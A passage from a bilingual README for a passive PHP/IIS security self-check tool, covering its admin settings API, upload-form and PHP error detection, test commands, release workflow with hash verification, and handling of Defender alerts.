API：独立管理员登录后 `GET /api/admin/settings`，`POST /api/admin/settings/validate`（`document` 为 JSON 文本），`POST /api/admin/settings/save`（增加读取时的 `revision`）；POST 需要同源和 `X-Requested-With: PHP-SelfCheck`。并发修订返回 409，需保留草稿并重新加载合并。

## 上传入口与运行异常线索

扫描会在已有响应中被动提取最多 16 个上传表单：处理入口来源与路径、方法、multipart 声明、文件字段名和默认上传进度字段。外部入口只标为引用，不访问；不保存查询参数、片段和表单值。只处理最多 128 KiB 响应和 512 个标签，跳过注释、script/style；动态生成或复杂 HTML 可能遗漏。结果在“证据与下一步”展示，JSON 的 `assessment.surfaces` 保留结构化线索及分析上限信息，历史记录不重新判定。

同时识别响应中已有的 PHP 内存耗尽、会话解码/序列化处理器、文件包含错误文本。只保存错误类别及解释，不保存可能含文件路径或敏感数据的错误原文。不主动制造错误；错误文本可能是文档或伪造，不提升版本结论或确认 CVE。

可选 `collect --php-command` 和受鉴权保护的 Web 运行时辅助脚本还会采集 `session.serialize_handler`、`session.save_handler`、`session.upload_progress.cleanup`。CLI 与 Web 配置必须分别核验；导入报告仍标为未经独立核验。管理员和开发者都可在各自有权访问的结果中查看这些材料。

与社区项目的能力对照和取舍见 [能力对照](docs/capability-comparison.md)。

## 开发验证

```bash
cargo test --locked -j 4 -- --test-threads=1
cargo fmt --all --check
cargo clippy --locked --all-targets -- -D warnings
```

功能测试串行执行，避免受限 CPU 环境中 PBKDF2 认证与并行测试争用而触发应用 15 秒期限；应用期限不作放宽。

测试覆盖基线边界、特征误报与 Cookie 脱敏、危险 URL、混合 DNS、特殊地址、逐跳范围校验、重定向上限、HTTP 阻断状态、固定 IP 的真实模拟 HTTP 传输、响应体截断、TLS 协议拒绝、PBKDF2 密码校验、配置权限、HTTP 认证、Host/Origin、任务隔离、报告导入、Web/CLI 隔离、修复前后对比、离线六规则 PoC、CSV 导出与重启中断。网络测试只访问进程内本地测试服务，不扫描真实资产。生产扫描规则没有本地地址放行开关。

`node --test tests/ui-state.cjs` 可选验证前端任务状态（需 Node.js，运行服务不需要）。

真实公司资产、企业证书/代理、Docker 构建、生产容量和跨架构分发仍需在对应部署环境验证。历史版本的验证记录与发布回执见 [验证记录归档](docs/validation-history.md)；文档索引见 [docs/README.md](docs/README.md)。

## 发布流程

完整版和 Windows 独立版统一在 `main` 开发。默认每次打包都从同一份通过测试的 `main` 提交发布两个 Release。两版分别维护版本号、标签和附件，也可以按需单独构建或发布。

1. 在同一次提交中分别更新根目录和 `release/nemes-local/` 的 `Cargo.toml`、`Cargo.lock`，同步脚本、程序版本和发布说明。推送到 `main` 后记录完整提交号，核对 Windows 测试和独立版打包结果。
2. **完整版**使用该提交的 `vX.Y.Z` 标签发布 Windows 和 Linux 包，保留为 GitHub Latest。
3. **独立版**从该提交导出独立源码，沿用 `nemes-local-vX.Y.Z` 标签，在导出提交说明中保留 `Standalone source export from <main 提交号>.`。按下文流程上传、核验并公开发布，独立版不占用 Latest。
4. **双版验收**需要 Python 3.11 及以上版本和已登录的 GitHub CLI。在仓库中运行 `git fetch origin main` 和 `python3 scripts/verify-release-pair.py <main 提交号>`。脚本只读核对完整版标签、独立版导出记录、两版公开状态和 Latest 归属，重新下载附件校验 SHA-256，并将脚本附件与源提交逐字节比对。全部通过后输出两条发布链接。若一版尚未完成，只补发缺少的版本，保留已公开的标签和附件。

### 完整版

`.github/workflows/release.yml` 在推送与 Cargo.toml 版本一致的 `vX.Y.Z` 标签时执行，也支持从 Actions 页面手工选择已有标签运行。Windows MSVC 与 Linux musl 在各自系统上执行测试、发布构建和本地启动检查，再打包两个平台的程序、示例配置、文档及许可证。

两个平台都通过后才创建草稿 Release、上传附件、下载回验 SHA-256 并公开发布；已公开的附件不会被自动覆盖。`release-manifests` 分支保存发布回执（链接、源提交及校验值），便于核对发布状态。

### Windows 本机自查独立发布包 / Standalone Windows local check

独立版使用 `release/nemes-local/Cargo.toml` 和单独的依赖锁文件，编译 GPUI 窗口与共享的本机自查模块。使用 Rust 1.100.1、MSVC 与含 fxc.exe 的 Windows SDK。

The standalone build uses an independent manifest and lock file. Build the GPUI window and local checker on Windows x64 with Rust 1.100.1, MSVC and the Windows SDK including fxc.exe.

```bat
set "CARGO_TARGET_X86_64_PC_WINDOWS_MSVC_RUSTFLAGS=-C target-feature=+crt-static"
cargo +1.100.1 build --release --locked --target x86_64-pc-windows-msvc --manifest-path release/nemes-local/Cargo.toml
```

[Windows 专项打包流程](.github/workflows/nemes-local-package.yml) 检查独立版 `IIS-check.exe` 与脚本。发布文件包括 `nemes-local-vX.Y.Z-windows-x86_64.zip`、`check-nemesiis.ps1` 和 `SHA256SUMS`。独立版使用 `nemes-local-vX.Y.Z` 标签，完整版使用 `vX.Y.Z`。

The Windows package workflow checks the standalone `IIS-check.exe` and the script. Release files include `nemes-local-vX.Y.Z-windows-x86_64.zip`, `check-nemesiis.ps1` and `SHA256SUMS`. Standalone releases use the tag `nemes-local-vX.Y.Z`. Full releases use `vX.Y.Z`.

独立版发布时，使用同一提交由 `main` 推送触发且成功的打包运行，手动运行的构建仅用于验证。在对应标签创建 Release 草稿，正文写入已核验的 ZIP SHA-256。通过 [独立版上传流程](.github/workflows/nemes-local-upload.yml) 传入运行 ID、标签和 ZIP SHA-256。流程会上传并回验三个附件，**完成后仍是草稿**。核对发布说明及预发布标记后，另行公开该 Release，并关闭 Latest 选项。

如遇 Defender 告警，请保留隔离和原始事件。事件 1116 记录检测对象，按检测 ID、时间、路径关联 1117 的动作与状态。允许操作不能证明已处置。1118 和 1119 表示处置失败。由安全团队核对该版本哈希，按组织授权向微软提交复核。不要将事件原文、内网路径或样本公开上传。
For a Defender alert, preserve quarantine and original events. Correlate event 1116 to 1117 by detection ID, time and file. Check the actual action and status. An Allow action does not establish remediation. Events 1118 and 1119 indicate failed actions. Security staff should verify release hashes and seek Microsoft review under organizational policy. Keep internal paths, samples and event XML private.

[Defender 事件说明 / Defender events](https://learn.microsoft.com/defender-endpoint/troubleshoot-microsoft-defender-antivirus#event-id-1116) · [微软提交入口 / Microsoft submission](https://www.microsoft.com/en-us/wdsi/filesubmission)
